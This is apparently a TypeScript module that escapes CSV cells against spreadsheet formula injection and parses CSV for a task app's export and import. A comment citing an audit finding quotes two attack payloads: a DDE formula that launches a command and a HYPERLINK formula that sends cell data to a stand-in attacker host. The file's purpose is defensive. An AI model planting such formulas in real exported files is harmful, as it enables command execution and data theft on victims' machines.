/**
 * Minimal RFC-4180-ish CSV for the export/import basic columns
 * (plan.md §6.9). Quoting handles commas, quotes and newlines.
 */

/**
 * Characters that make Excel / Sheets / LibreOffice treat a cell as a FORMULA
 * rather than text. Task titles, descriptions, list names and tags all reach
 * the export, and any project collaborator can author them — so a title of
 * `=cmd|'/c calc'!A0` or `=HYPERLINK("https://evil/?d="&A1,"x")` would execute
 * or exfiltrate when a victim opens the downloaded file (audit finding M-2).
 */
const FORMULA_PREFIXES = ['=', '+', '-', '@', '\t', '\r'];

/**
 * Neutralize a leading formula trigger by prefixing an apostrophe — the
 * spreadsheet convention for "this cell is literal text". The apostrophe is
 * consumed on display, so round-tripping through import still yields the
 * original string (see stripFormulaGuard).
 */
export function neutralizeFormula(value: string): string {
  return FORMULA_PREFIXES.some((p) => value.startsWith(p)) ? `'${value}` : value;
}

/** Undo {@link neutralizeFormula} so export -> import is lossless. */
export function stripFormulaGuard(value: string): string {
  return value.startsWith("'") && FORMULA_PREFIXES.some((p) => value.startsWith(p, 1))
    ? value.slice(1)
    : value;
}

export function csvEscape(value: string): string {
  const safe = neutralizeFormula(value);
  if (/[",\n\r]/.test(safe)) return `"${safe.replace(/"/g, '""')}"`;
  return safe;
}

export function toCsv(headers: string[], rows: string[][]): string {
  const lines = [headers.map(csvEscape).join(',')];
  for (const row of rows) lines.push(row.map(csvEscape).join(','));
  return `${lines.join('\r\n')}\r\n`;
}

/** Parse CSV text into rows of fields (handles quoted fields + CRLF). */
export function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let field = '';
  let row: string[] = [];
  let inQuotes = false;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (inQuotes) {
      if (ch === '"') {
        if (text[i + 1] === '"') {
          field += '"';
          i += 1;
        } else {
          inQuotes = false;
        }
      } else {
        field += ch;
      }
    } else if (ch === '"') {
      inQuotes = true;
    } else if (ch === ',') {
      row.push(field);
      field = '';
    } else if (ch === '\n' || ch === '\r') {
      if (ch === '\r' && text[i + 1] === '\n') i += 1;
      row.push(field);
      field = '';
      rows.push(row);
      row = [];
    } else {
      field += ch;
    }
  }
  if (field !== '' || row.length > 0) {
    row.push(field);
    rows.push(row);
  }
  // drop fully-empty trailing rows
  return rows.filter((r) => r.some((f) => f.trim() !== ''));
}
